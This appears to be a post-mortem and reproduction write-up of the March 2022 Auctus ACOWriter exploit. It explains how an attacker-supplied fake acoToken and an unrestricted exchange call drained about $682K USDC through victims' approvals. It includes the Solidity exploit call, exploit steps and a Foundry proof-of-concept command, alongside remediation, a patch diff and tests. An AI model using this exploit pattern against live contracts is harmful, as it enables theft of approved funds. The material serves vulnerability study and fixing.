# Auctus (ACO) Exploit — `ACOWriter` Trusts Attacker-Supplied `acoToken` + Arbitrary `exchange` Call

> **Vulnerability classes:** vuln/logic/missing-validation · vuln/dependency/unsafe-external-call · vuln/access-control/untrusted-input

> **Reproduction:** the PoC compiles & runs in an isolated Foundry project at
> [this project folder](.). Full verbose trace: [output.txt](output.txt).
> Verified vulnerable source: [ACOWriter.sol](sources/ACOWriter_E7597F/ACOWriter.sol),
> [ERC20Proxy.sol](sources/ERC20Proxy_95E6F4/ERC20Proxy.sol).

---

## Key info

| | |
|---|---|
| **Loss** | ~$682K USDC pulled from the ACO protocol's collateral/escrow holder (`0xCB32…993B`) |
| **Vulnerable contract** | `ACOWriter` — [`0xE7597F774fD0a15A617894dc39d45A28B97AFa4f`](https://etherscan.io/address/0xE7597F774fD0a15A617894dc39d45A28B97AFa4f#code) |
| **0x ERC20Proxy (legit path)** | `0x95E6F48254609A6ee006F7D493c8e5fB97094ceF` |
| **Attacker** | this test contract (anyone) |
| **Chain / block / date** | Ethereum mainnet / 14,460,635 / Mar 2022 |
| **Bug class** | Untrusted input + missing validation — `ACOWriter.write` accepts arbitrary `acoToken` (trusts `collateral()`/`strikeAsset()`/`mint*`/`balanceOf`/`approve`/`transfer`) **and** attacker-controlled `exchangeAddress` + raw `exchangeData` for a low-level call. |

---

## TL;DR

Attacker passes **itself** as `acoToken` (implements minimal `IACOToken` surface):

- `collateral()` → `address(0)` (takes 1-wei ETH "mint" branch)
- `strikeAsset()` → `address(this)` (fake strike transfer)
- All other methods stub success

Call:

```solidity
acowrite.write{value: 1}(
    address(this), 1,
    address(usdc),
    abi.encodeWithSelector(transferFrom.selector, 0xCB32…993B, msg.sender, usdc.balanceOf(0xCB32…))
);
```

In `write` → `_sellACOTokens`:

```solidity
address _collateral = IACOToken(acoToken).collateral(); // 0
if (_isEther(_collateral)) { IACOToken(acoToken).mintToPayable{value:1}(msg.sender); }

uint256 acoBalance = _balanceOfERC20(acoToken, address(this));
_approveERC20(acoToken, erc20proxy, acoBalance);           // on fake

(bool success,) = _exchange.call{value: address(this).balance}(exchangeData);
// _exchange == USDC → USDC.transferFrom(VICTIM, attacker, 682255200072)
// executes with msg.sender == ACOWriter (which held allowance)

address token = IACOToken(acoToken).strikeAsset(); // self
_transferERC20(token, msg.sender, ...);                    // fake
```

Logs: `After exploit, USDC balance of attacker: 682255200072`

**Note on ERC20Proxy**: Only a harmless `approve(fake, proxy, 1)` touches it. The drain is a direct call to the USDC contract via the unauthenticated exchange path.

---

## Root cause

1. No validation that `acoToken` is a genuine ACO deployment. All IACOToken methods are called on attacker-controlled code.
2. `setExchange` + `_exchange.call{value:...}(exchangeData)` is completely open — intended for 0x sales of minted ACOs but usable for arbitrary actions while the writer context (balances + approvals) is live.

Pre-existing user approvals `USDC.approve(ACOWriter, ...)` (required for the legitimate ERC20-collateral `write` path) become the spending authority for the attacker-controlled transferFrom.

---

## Vulnerable Functions (ACOWriter.sol)

```solidity
function write(address acoToken, uint256 collateralAmount, address exchangeAddress, bytes memory exchangeData)
    nonReentrant setExchange(exchangeAddress) public payable
{
    require(msg.value > 0 && collateralAmount > 0);
    address _collateral = IACOToken(acoToken).collateral();
    if (_isEther(_collateral)) {
        IACOToken(acoToken).mintToPayable{value: collateralAmount}(msg.sender);
    } else { /* ERC20 collateral path using caller approvals */ ... }
    _sellACOTokens(acoToken, exchangeData);
}

function _sellACOTokens(address acoToken, bytes memory exchangeData) internal {
    uint256 acoBalance = _balanceOfERC20(acoToken, address(this));
    _approveERC20(acoToken, erc20proxy, acoBalance);
    (bool success,) = _exchange.call{value: address(this).balance}(exchangeData);
    require(success, "...");
    address token = IACOToken(acoToken).strikeAsset();
    ... _transferERC20(token, msg.sender, ...) ...
    if (address(this).balance > 0) msg.sender.transfer(...);
}
```

(See full source in `sources/ACOWriter_E7597F/ACOWriter.sol` + `IACOToken.sol`.)

---

## Exploit Steps

1. Attacker contract implements lying `collateral()=0`, `strikeAsset()=self`, success stubs for mint/balance/approve/transfer.
2. Call `write{value:1}(self, 1, USDC, transferFrom(VICTIM, attacker, amt))`.
3. Writer follows ETH branch (1 wei), fakes balances/approves, performs the attacker-supplied call (USDC transferFrom succeeds because caller==ACOWriter), fakes strike transfer.
4. Attacker receives funds.

---

## Preconditions

- ACOWriter reachable.
- Target holder has non-zero USDC balance + prior `approve(ACOWriter, X)`.
- 1 wei available.

---

## Remediation

- Whitelist `acoToken` from official factory.
- Do not derive token movement targets or perform arbitrary calls from untrusted `acoToken` / `exchange*` inputs.
- Restrict `exchangeAddress` (or remove raw call) and validate `exchangeData`.
- Prefer exact-amount approvals or permit flows.

---

## Fix

**Only let write() call the 0x exchange.** `write()` now requires `exchangeAddress` to be the
0x Exchange v3 contract, held in a new constant `ZRX_EXCHANGE`. Before, it `call`ed any address
the caller named. Two blank lines are replaced and nothing else changes: no storage layout change,
no constructor change, and `write` keeps its signature. Any other `exchangeAddress` reverts.

```diff
 contract ACOWriter {
-    
+    address constant internal ZRX_EXCHANGE = 0x61935CbDd02287B511119DDb11Aeb42F1593b7Ef; // 0x Exchange v3, the exchange behind erc20proxy
     /**
      * @dev The WETH address.
      */
@@
     {
         require(msg.value > 0,  "ACOWriter::write: Invalid msg value");
         require(collateralAmount > 0,  "ACOWriter::write: Invalid collateral amount");
-        
+        require(exchangeAddress == ZRX_EXCHANGE, "ACOWriter::write: Invalid exchange");
         address _collateral = IACOToken(acoToken).collateral();
         if (_isEther(_collateral)) {
             IACOToken(acoToken).mintToPayable{value: collateralAmount}(msg.sender);
```

**Why it stops the exploit.** The drain is one step: `_sellACOTokens` runs
`_exchange.call{value: address(this).balance}(exchangeData)` with `_exchange` set to the USDC
contract and `exchangeData` set to `transferFrom(victimHolder, attacker, 682,255,200,072)`. USDC
sees `ACOWriter` as the caller and spends the victim's unlimited approval to it. With the fix,
`write()` stops at the new check because USDC is not the 0x exchange. That happens before the fake
`acoToken` is even asked for its `collateral()`. The transaction reverts with
`ACOWriter::write: Invalid exchange`. The victim holder keeps all 682,255.200072 USDC and the
attacker receives nothing. The patch does not add an `acoToken` whitelist, and neither did
Auctus's V2. Once the call target is fixed to 0x, a fake `acoToken` can only move the caller's own
funds: ETH it sent, or collateral pulled from `msg.sender`.

**Provenance.** Auctus did not change this contract after the drain. Its response was to warn
users to revoke their approvals to `ACOWriter`
([Revoke.cash summary](https://revoke.cash/exploits/auctus)). Auctus had already retired this
contract in May 2021 in favour of
[`ACOWriterV2`](https://github.com/AuctusProject/aco/blob/6111b69151336cb43b221f080a4d1cc3c08451de/smart-contracts/contracts/periphery/ACOWriterV2.sol),
which has no `exchangeAddress` parameter and always calls a `zrxExchange` fixed at deployment.
This patch backports that fix with two differences. First, the exchange is a constant instead of
an immutable, because an etch patch cannot run a constructor. The address is 0x Exchange v3, the
exchange paired with the 0x ERC20Proxy (`0x95e6…4cef`) that this contract approves, according to
0x's published mainnet contract addresses. Second, the parameter is kept, and checked, so the
external interface does not change. The Remediation list above also suggests whitelisting
`acoToken`. That is not needed to stop this drain and Auctus's V2 does not do it.

**Verified with Foundry.** The patched source ([patch/src/ACOWriter.sol](patch/src/ACOWriter.sol))
is compiled with the on-chain contract's exact compiler settings (Solidity 0.6.6, optimizer 200
runs), immutables carried over, and etched over the live `ACOWriter` at the fork block
([patch/runtime/](patch/runtime/0xe7597f774fd0a15a617894dc39d45a28b97afa4f.hex)).
[test/Auctus_patch.sol](test/Auctus_patch.sol) runs the same attack against both versions:

```bash
_shared/run_poc.sh 2022-03-Auctus_exp -vv
```

| Test | Result |
|---|---|
| `test_vulnerable_exploitDrainsApprovedUsdc` (control, original code) | PASS: attacker receives 682,255.200072 USDC; the victim holder goes to 0 |
| `test_patched_exploitBlocked` (same attack, patched code) | PASS: reverts with `ACOWriter::write: Invalid exchange`; the victim keeps 682,255.200072 USDC, the attacker gets 0, and the victim's unlimited approval to `ACOWriter` is unchanged |
| `test_patched_writeAndSellThroughZrxStillWorks` (functionality) | PASS: an honest user writes 1 ETH of ETH-collateral options and sells them through a stand-in 0x exchange and ERC20Proxy in one `write()`. The user gets the 50e6-unit premium in a mock token, the maker gets the options, and the writer keeps nothing. The same call with any other exchange address reverts |

**Try it.** In the EVM Playground above, switch from **Vulnerable** to **Patched** to replay the
same attack against the fixed `ACOWriter`. "Go to the fix" jumps to the new `require` in
`write()`, where the attacker's call reverts.

---

## How to reproduce

```bash
_shared/run_poc.sh 2022-03-Auctus_exp -vvvvv
```

Result: `[PASS] test()` + attacker USDC balance = 682255200072.

Full trace in `output.txt`. Also see `test/Auctus.sol` (standalone `AuctusDrain`).

---

*Reference: Auctus ACO ACOWriter untrusted acoToken + exchange call, Mar 2022.*